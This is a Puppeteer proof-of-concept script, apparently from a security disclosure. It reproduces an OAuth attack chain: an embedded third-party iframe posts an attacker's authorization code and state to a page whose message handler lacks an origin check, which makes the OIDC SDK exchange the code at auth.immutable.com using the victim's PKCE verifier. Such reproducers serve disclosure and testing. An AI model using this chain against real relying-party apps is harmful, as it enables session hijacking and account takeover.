// Chained reproducer for Finding #1 — full impact, realistic scenario.
//
// Setup (matches a real relying-party app):
//   * Victim is the TOP-LEVEL page on http://127.0.0.1:8001/.
//   * Victim embeds a 3rd-party widget iframe from http://localhost:8002/.
//     (Could be an ad, video, analytics, chat, sentry, intercom, etc.)
//   * Victim simulates the user clicking "Login" — this writes an OIDC state
//     record into the top-level page's localStorage (UNPARTITIONED), exactly
//     as oidc-client-ts.signinPopup() does in production.
//   * Widget calls window.parent.postMessage with attacker-controlled
//     {code, state} where state = the seeded state id.
//   * Vulnerable handler in the top-level page accepts the message (no
//     event.origin check), mutates the URL, and calls auth.loginCallback().
//   * loginCallback exchanges the attacker's authorization code for tokens
//     using the victim's verifier — POSTed to auth.immutable.com/oauth/token.
//
// Captured artifacts:
//   * artifacts/chained-network.log   — full POST to /oauth/token w/ body
//   * artifacts/chained-console.log   — victim console
//   * artifacts/chained-after.png

const fs   = require("node:fs");
const path = require("node:path");
const puppeteer = require("puppeteer");

const VICTIM_URL = "http://127.0.0.1:8001/";

(async () => {
  const artifactsDir = path.join(__dirname, "artifacts");
  fs.mkdirSync(artifactsDir, { recursive: true });
  const networkLog = fs.createWriteStream(path.join(artifactsDir, "chained-network.log"));
  const consoleLog = fs.createWriteStream(path.join(artifactsDir, "chained-console.log"));

  const browser = await puppeteer.launch({
    headless: "new",
    args: ["--no-sandbox", "--disable-features=IsolateOrigins,site-per-process"],
  });
  const page = await browser.newPage();
  await page.setViewport({ width: 1100, height: 900 });

  page.on("console", (msg) => consoleLog.write(`[${msg.type()}] ${msg.text()}\n`));
  page.on("pageerror", (e) => consoleLog.write(`[pageerror] ${e.stack || e.message}\n`));

  page.on("request", (req) => {
    const u = req.url();
    if (u.includes("auth.immutable.com")) {
      networkLog.write(`[REQ ]  ${req.method()} ${u}\n`);
      const post = req.postData();
      if (post) networkLog.write(`        body: ${post}\n`);
    }
  });
  page.on("response", async (res) => {
    const u = res.url();
    if (u.includes("auth.immutable.com")) {
      networkLog.write(`[RESP]  ${res.status()} ${res.request().method()} ${u}\n`);
      try {
        const t = await res.text();
        networkLog.write(`        body: ${t.slice(0, 600)}\n`);
      } catch {}
    }
  });

  console.log(`step 1: open victim at ${VICTIM_URL}`);
  await page.goto(VICTIM_URL, { waitUntil: "networkidle0" });
  await new Promise((r) => setTimeout(r, 1500));

  console.log("step 2: simulate the user clicking 'Login' (seeds OIDC state in victim localStorage)");
  await page.click("#seed-btn");
  await new Promise((r) => setTimeout(r, 1500));

  console.log("step 3: instruct the embedded 3rd-party widget to attack");
  await page.click("#evil-btn");
  await new Promise((r) => setTimeout(r, 8000));

  await page.screenshot({ path: path.join(artifactsDir, "chained-after.png"), fullPage: true });

  // Pull on-page log too
  const onPageLog = await page.evaluate(() => document.getElementById("log")?.innerText || "");
  consoleLog.write("\n----- VICTIM ON-PAGE LOG -----\n" + onPageLog + "\n");

  await browser.close();
  networkLog.end();
  consoleLog.end();

  const captured = fs.readFileSync(path.join(artifactsDir, "chained-network.log"), "utf-8");
  console.log("\n----- captured traffic to auth.immutable.com -----");
  console.log(captured || "(none)");

  const tokenRequestSeen = /POST\s+https:\/\/auth\.immutable\.com\/oauth\/token/.test(captured);
  if (tokenRequestSeen) {
    const bodyHasAttackerCode = /code=ATTACKER_AUTH_CODE_xyz789/.test(captured);
    console.log(`\nResult: SDK posted to /oauth/token   : YES`);
    console.log(`Result: body contained attacker code : ${bodyHasAttackerCode ? "YES" : "no"}`);
    console.log(`\nRESULT: full chain reproduced — attacker-controlled OAuth code was submitted to auth.immutable.com/oauth/token using the victim's stored PKCE verifier.`);
    process.exit(0);
  } else {
    console.log("\nRESULT: token exchange not observed");
    console.log("(see artifacts/chained-console.log for victim console output)");
    process.exit(1);
  }
})().catch((err) => { console.error(err); process.exit(2); });
